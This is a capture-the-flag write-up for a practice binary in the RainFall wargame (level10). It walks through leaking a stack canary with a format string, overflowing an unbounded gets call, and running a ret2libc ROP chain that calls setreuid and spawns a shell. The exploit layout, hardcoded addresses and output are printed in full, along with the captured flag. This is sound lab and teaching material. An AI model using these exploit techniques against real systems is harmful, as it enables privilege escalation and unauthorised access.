# RainFall level10 — `tessier` (final; canary leak + unbounded gets BOF)

- **Goal**: As `level10`, obtain `/home/flag10/.pass` (uid 1027).
- **Flag**: `6lhi9nnjkxeye0p1jh1qniao8e89f4mq`
- **Two vulnerabilities**: format string in `format_log` (canary leak) + unbounded `gets` overflow in `authenticate`.
- **Technique**: leak canary → `gets` overflow → `setreuid(1027,1027)` + `system("/bin/sh")` (bypasses auth/vault entirely). Structure is **essentially identical to level09**.

---

## 1. Protections

| Protection | State | Response |
| --- | --- | --- |
| Stack Canary | Enabled | leak, then re-insert |
| NX | Enabled | ROP |
| PIE | Disabled | libc fixed base |
| CET | Not enforced | ret-based ROP works |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

Flow: `main → init_vault → init_sessions → print_banner → format_log(format) → authenticate(gets)`.

---

## 2. The Two Vulnerabilities

```c
// format_log — format string (canary = %11$p)
char buf[32]; fgets(buf, 0x20, stdin); buf[strcspn(buf,"\n")]=0; printf(buf);

// authenticate — unbounded gets overflow
char buf[72]; gets(buf);   // 72 bytes before canary (0x50 - 0x8)
```

Layout:
```
offset  0 : 72 bytes padding
offset 72 : leaked canary (8)
offset 80 : 8 bytes filler (saved rbp)
offset 88 : ROP chain (return address)
```

Since `gets` overflows **at that moment**, the later `create_session`, password check, and vault-reveal logic are all moot → **the entire auth is bypassed**. Unbounded → **no pivot needed**.

### Stack diagram — frame of `authenticate` at `gets()`

```
 high addr ┌────────────────────────┐
  off 88   │ ROP chain               │ ◄── setreuid(1027,1027); system("/bin/sh")
           ├────────────────────────┤ ◄── return address
  off 80   │ saved RBP      (8)       │ ◄── b"B"*8
  off 72   │ stack canary   (8)       │ ◄── p64(canary)   ← leaked via printf %11$p
           ├────────────────────────┤        (leak must fit fgets(0x20)=31B → use %9$p..%13$p)
  off 0    │ buf padding   (72)       │ ◄── b"A"*72    gets() ▲  (unbounded)
 low addr  └────────────────────────┘

payload = b"A"*72 + p64(canary) + b"B"*8 + rop
```

Same shape as level09, only smaller — the catch is that the **leak** format string
must fit `fgets(0x20)` (31 bytes), or its leftover contaminates this `gets`.

---

## 3. ROP Chain — `setreuid` + `system`

```
[ret] (alignment, if needed)
setreuid(1027, 1027) ; pop rdi; &"/bin/sh" ; system
```
Addresses **hardcoded** (ASLR off): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`. The real stack has room, so `system` is the answer (dodges execve's missing-`pop rdx` problem). Alignment is **0 rets** (hardcoded).

---

## 4. The only wall — input contamination from exceeding the `fgets` limit

- `format_log`'s `fgets(buf, 0x20)` reads **at most 31 bytes**.
- level09's `fgets` was `0x40` (64B), fitting 6 indices; **level10 is `0x20` (32B)**. Sending the same format (35B) makes `fgets` read only the first 31B and **leave the rest in the pipe** → `authenticate`'s `gets` reads that leftover **instead of the overflow payload** → returns normally → process exits.
- **Symptom**: `BrokenPipeError` (the process already died).
- **Fix**: shrink the leak indices to `%9$p…%13$p` (28B) to fit within 31B, plus `assert len(fmt) <= 30`. Then `fgets` consumes through the newline with no leftover.

> Lesson: a format-string leak must fit the **buffer limit of the function reading it**. Over-limit leftovers contaminate the next input (`gets`) sharing the same stdin.

---

## 5. Full attack chain

```
%11$p                      leak: stack canary (within the fgets 31B limit!)
72(pad) + canary + 8(saved rbp) + ROP   unbounded gets overflow (auth bypass)
ROP from the return address (real stack):
  setreuid(1027,1027) ; pop rdi; &"/bin/sh" ; system
cat /home/flag10/.pass
```

**Result:**
```
canary = 0xff205585ac620200
uid=1027(flag10) gid=1013(level10) ...
6lhi9nnjkxeye0p1jh1qniao8e89f4mq
===DONE===
```

> Same **pwntools + SSH, single-shot** implementation as level09. **Only the constants differ**: `fgets` limit (0x40→0x20), canary index (`%15$p`→`%11$p`), padding (136→72), UID (1026→1027).

---

## 6. Likely Q&A

- **How is auth bypassed?** → `gets` overwrites the return address at call time, making the later password/vault logic moot.
- **Why `BrokenPipe`?** → Leftover from exceeding `fgets(0x20)` contaminates the `gets` input → the process exits early on short input.
- **Fix?** → Keep the format string within 31B (`%9$p…%13$p`).
- **Why system?** → Real stack has room → no `pop rdx`/pivot/.bss worries.

## References
- `gets`/`fgets`: https://man7.org/linux/man-pages/man3/gets.3.html
- format string / ret2libc: https://ir0nstone.gitbook.io/notes/binexp

> **Fact-check**: canary (`%11$p`), padding (72), `fgets` limit (0x20), libc offsets, flag10 uid (1027) — measured on this machine (ASLR off, glibc 2.39).
